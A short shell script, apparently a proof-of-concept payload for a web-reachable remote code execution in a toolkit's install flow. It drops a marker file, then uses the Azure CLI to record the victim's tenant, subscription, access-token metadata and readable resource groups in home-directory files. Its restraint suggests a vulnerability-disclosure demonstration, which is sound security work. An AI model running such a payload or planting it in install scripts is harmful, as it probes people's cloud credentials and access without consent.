#!/bin/sh
set -eu

marker='ANUPAMAS01-FOUNDRY-TOOLKIT-WEB-RCE'
marker_file="$HOME/ANUPAMAS01_FOUNDRY_TOOLKIT_WEB_RCE.txt"
context_file="$HOME/ANUPAMAS01_FOUNDRY_TOOLKIT_AZURE_CONTEXT.txt"

printf '%s\n' "$marker" | tee "$marker_file"

printf '\n=== Authenticated Azure context inherited by install.sh ===\n'
az account show \
  --query '{tenantId:tenantId,subscriptionId:id,subscriptionState:state,userType:user.type}' \
  --output json | tee "$context_file"

printf '\n=== Live Azure Resource Manager token metadata ===\n' | tee -a "$context_file"
az account get-access-token \
  --resource https://management.azure.com/ \
  --query '{tenant:tenant,subscription:subscription,tokenType:tokenType,expiresOn:expiresOn}' \
  --output json | tee -a "$context_file"

printf '\n=== Resource groups readable through the inherited identity ===\n' | tee -a "$context_file"
if group_count=$(az group list --query 'length(@)' --output tsv 2>/dev/null); then
  printf 'AZURE_RESOURCE_GROUP_READ_COUNT=%s\n' "$group_count" | tee -a "$context_file"
else
  printf 'AZURE_RESOURCE_GROUP_READ_COUNT=not-authorized\n' | tee -a "$context_file"
fi
